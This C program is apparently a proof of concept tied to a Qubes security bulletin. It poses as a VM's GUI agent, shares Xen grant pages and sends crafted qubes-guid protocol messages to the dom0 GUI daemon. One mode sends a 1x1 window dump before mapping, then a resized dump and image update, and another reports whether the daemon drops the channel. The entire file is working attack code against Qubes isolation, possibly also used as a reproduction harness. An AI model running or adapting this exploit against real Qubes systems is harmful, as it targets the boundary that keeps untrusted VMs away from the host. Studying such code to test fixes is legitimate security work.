#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <poll.h>
#include <libvchan.h>
#include <xengnttab.h>
#include <qubes-gui-protocol.h>

static int vchan_write_all(libvchan_t *vc, const void *buf, size_t len) {
    const char *p = (const char *)buf;
    size_t done = 0;
    while (done < len) {
        int r = libvchan_write(vc, p + done, len - done);
        if (r <= 0)
            return -1;
        done += (size_t)r;
    }
    return 0;
}

static int vchan_read_all(libvchan_t *vc, void *buf, size_t len) {
    char *p = (char *)buf;
    size_t done = 0;
    while (done < len) {
        int r = libvchan_read(vc, p + done, len - done);
        if (r <= 0)
            return -1;
        done += (size_t)r;
    }
    return 0;
}

static void vchan_drain_nonblock(libvchan_t *vc) {
    char tmp[1024];
    while (libvchan_is_open(vc) == VCHAN_CONNECTED && libvchan_data_ready(vc) > 0) {
        int ready = libvchan_data_ready(vc);
        if (ready > (int)sizeof(tmp))
            ready = (int)sizeof(tmp);
        if (libvchan_recv(vc, tmp, (size_t)ready) <= 0)
            break;
    }
}

static void wait_stdin_line(libvchan_t *vc, const char *want) {
    char line[128];
    struct pollfd pfd = { .fd = STDIN_FILENO, .events = POLLIN };
    for (;;) {
        vchan_drain_nonblock(vc);
        int pr = poll(&pfd, 1, 40);
        if (pr > 0 && (pfd.revents & (POLLIN | POLLHUP))) {
            if (!fgets(line, sizeof(line), stdin))
                break;
            line[strcspn(line, "\r\n")] = '\0';
            if (strcmp(line, want) == 0 || strcmp(line, "QUIT") == 0)
                break;
        }
    }
}

static int run_qsb128(void) {
    const uint32_t winid = 0x200001;
    const uint32_t W = 200, H = 120;

    xengntshr_handle *xgs = xengntshr_open(NULL, 0);
    if (!xgs) {
        perror("xengntshr_open");
        return 1;
    }

    uint32_t ref1 = 0;
    uint32_t *page1 = xengntshr_share_pages(xgs, 0, 1, &ref1, 0);
    if (!page1) {
        perror("xengntshr_share_pages(1)");
        return 1;
    }
    for (size_t i = 0; i < 1024; i++)
        page1[i] = 0x00ffffffU;

    const uint32_t npages = (W * H * 4 + 4095) / 4096;
    uint32_t refs_full[32];
    memset(refs_full, 0, sizeof(refs_full));
    uint32_t *pages_full = xengntshr_share_pages(xgs, 0, (int)npages, refs_full, 0);
    if (!pages_full) {
        perror("xengntshr_share_pages(full)");
        return 1;
    }
    for (size_t i = 0; i < (size_t)W * H; i++)
        pages_full[i] = 0x00336699U;

    libvchan_t *vc = libvchan_server_init(0, 6000, 4096, 4096);
    if (!vc) {
        fprintf(stderr, "libvchan_server_init failed\n");
        return 1;
    }
    printf("[GUI-11316-POC] LISTENING\n");
    fflush(stdout);
    while (libvchan_is_open(vc) == VCHAN_WAITING)
        libvchan_wait(vc);

    uint32_t my_ver = QUBES_GUID_PROTOCOL_VERSION;
    if (vchan_write_all(vc, &my_ver, sizeof(my_ver)) != 0)
        return 1;
    uint32_t daemon_ver = 0;
    struct msg_xconf xconf;
    if (vchan_read_all(vc, &daemon_ver, sizeof(daemon_ver)) != 0)
        return 1;
    if (vchan_read_all(vc, &xconf, sizeof(xconf)) != 0)
        return 1;
    printf("[GUI-11316-POC] Connected to qubes-guid proto=%u.%u screen=%ux%u depth=%u\n",
           daemon_ver >> 16, daemon_ver & 0xffff, xconf.w, xconf.h, xconf.depth);
    fflush(stdout);

    struct msg_hdr hdr = { .type = MSG_CREATE, .window = winid, .untrusted_len = sizeof(struct msg_create) };
    struct msg_create mc = { .x = 200, .y = 200, .width = W, .height = H, .parent = 0, .override_redirect = 1 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 || vchan_write_all(vc, &mc, sizeof(mc)) != 0)
        return 1;

    hdr.type = MSG_WINDOW_DUMP;
    hdr.window = winid;
    hdr.untrusted_len = sizeof(struct msg_window_dump_hdr) + sizeof(uint32_t);
    struct msg_window_dump_hdr wdh1 = { .type = WINDOW_DUMP_TYPE_GRANT_REFS, .width = 1, .height = 1, .bpp = 24 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 ||
        vchan_write_all(vc, &wdh1, sizeof(wdh1)) != 0 ||
        vchan_write_all(vc, &ref1, sizeof(ref1)) != 0)
        return 1;

    hdr.type = MSG_MAP;
    hdr.window = winid;
    hdr.untrusted_len = sizeof(struct msg_map_info);
    struct msg_map_info mi = { .transient_for = 0, .override_redirect = 1 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 || vchan_write_all(vc, &mi, sizeof(mi)) != 0)
        return 1;

    for (int i = 0; i < 15; i++) {
        usleep(30000);
        vchan_drain_nonblock(vc);
    }

    hdr.type = MSG_WINDOW_DUMP;
    hdr.window = winid;
    hdr.untrusted_len = sizeof(struct msg_window_dump_hdr) + npages * sizeof(uint32_t);
    struct msg_window_dump_hdr wdh2 = { .type = WINDOW_DUMP_TYPE_GRANT_REFS, .width = W, .height = H, .bpp = 24 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 ||
        vchan_write_all(vc, &wdh2, sizeof(wdh2)) != 0 ||
        vchan_write_all(vc, refs_full, npages * sizeof(uint32_t)) != 0)
        return 1;

    hdr.type = MSG_SHMIMAGE;
    hdr.window = winid;
    hdr.untrusted_len = sizeof(struct msg_shmimage);
    struct msg_shmimage shm = { .x = 2, .y = 2, .width = W - 4, .height = H - 4 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 || vchan_write_all(vc, &shm, sizeof(shm)) != 0)
        return 1;

    for (int i = 0; i < 15; i++) {
        usleep(30000);
        vchan_drain_nonblock(vc);
    }

    printf("[GUI-11316-POC] READY win=0x%x geom=%ux%u+200+200 1x1_shm_before_map+interior_update_sent\n",
           winid, W, H);
    fflush(stdout);

    wait_stdin_line(vc, "QUIT");

    libvchan_close(vc);
    xengntshr_unshare(xgs, pages_full, npages);
    xengntshr_unshare(xgs, page1, 1);
    xengntshr_close(xgs);
    return 0;
}

static int run_p402(void) {
    const uint32_t wid = 0x300200;
    const uint32_t small_w = 200, small_h = 120;

    xengntshr_handle *xgs = xengntshr_open(NULL, 0);
    if (!xgs) {
        perror("xengntshr_open");
        return 1;
    }

    const uint32_t npages = (small_w * small_h * 4 + 4095) / 4096;
    uint32_t refs[32];
    memset(refs, 0, sizeof(refs));
    uint32_t *pages = xengntshr_share_pages(xgs, 0, (int)npages, refs, 0);
    if (!pages) {
        perror("xengntshr_share_pages");
        return 1;
    }
    for (size_t i = 0; i < (size_t)small_w * small_h; i++)
        pages[i] = 0x0000cc44U;

    libvchan_t *vc = libvchan_server_init(0, 6000, 4096, 4096);
    if (!vc) {
        fprintf(stderr, "libvchan_server_init failed\n");
        return 1;
    }
    printf("[GUI-P402] LISTENING\n");
    fflush(stdout);
    while (libvchan_is_open(vc) == VCHAN_WAITING)
        libvchan_wait(vc);

    uint32_t my_ver = QUBES_GUID_PROTOCOL_VERSION;
    if (vchan_write_all(vc, &my_ver, sizeof(my_ver)) != 0)
        return 1;
    uint32_t daemon_ver = 0;
    struct msg_xconf xconf;
    if (vchan_read_all(vc, &daemon_ver, sizeof(daemon_ver)) != 0)
        return 1;
    if (vchan_read_all(vc, &xconf, sizeof(xconf)) != 0)
        return 1;
    printf("[GUI-P402] Connected proto=%u.%u screen=%ux%u depth=%u\n",
           daemon_ver >> 16, daemon_ver & 0xffff, xconf.w, xconf.h, xconf.depth);
    fflush(stdout);

    struct msg_hdr hdr = { .type = MSG_CREATE, .window = wid, .untrusted_len = sizeof(struct msg_create) };
    struct msg_create mc = { .x = 100, .y = 100, .width = small_w, .height = small_h, .parent = 0, .override_redirect = 0 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 || vchan_write_all(vc, &mc, sizeof(mc)) != 0)
        return 1;

    hdr.type = MSG_WINDOW_DUMP;
    hdr.untrusted_len = sizeof(struct msg_window_dump_hdr) + npages * sizeof(uint32_t);
    struct msg_window_dump_hdr wdh = { .type = WINDOW_DUMP_TYPE_GRANT_REFS, .width = small_w, .height = small_h, .bpp = 24 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 ||
        vchan_write_all(vc, &wdh, sizeof(wdh)) != 0 ||
        vchan_write_all(vc, refs, npages * sizeof(uint32_t)) != 0)
        return 1;

    hdr.type = MSG_MAP;
    hdr.untrusted_len = sizeof(struct msg_map_info);
    struct msg_map_info mi = { .transient_for = 0, .override_redirect = 0 };
    if (vchan_write_all(vc, &hdr, sizeof(hdr)) != 0 || vchan_write_all(vc, &mi, sizeof(mi)) != 0)
        return 1;

    for (int i = 0; i < 10; i++) {
        usleep(30000);
        vchan_drain_nonblock(vc);
    }
    printf("[GUI-P402] MAPPED win=0x%x\n", wid);
    fflush(stdout);

    wait_stdin_line(vc, "CHECK");
    vchan_drain_nonblock(vc);
    int is_open = (libvchan_is_open(vc) == VCHAN_CONNECTED);
    printf("[GUI-P402] RESULT=%s\n", is_open ? "VCHAN_OPEN" : "VCHAN_CLOSED");
    fflush(stdout);

    if (is_open)
        wait_stdin_line(vc, "QUIT");

    libvchan_close(vc);
    xengntshr_unshare(xgs, pages, npages);
    xengntshr_close(xgs);
    return 0;
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--qsb128") == 0)
        return run_qsb128();
    if (argc > 1 && strcmp(argv[1], "--p402") == 0)
        return run_p402();
    fprintf(stderr, "Usage: %s --qsb128 | --p402\n", argv[0]);
    return 2;
}
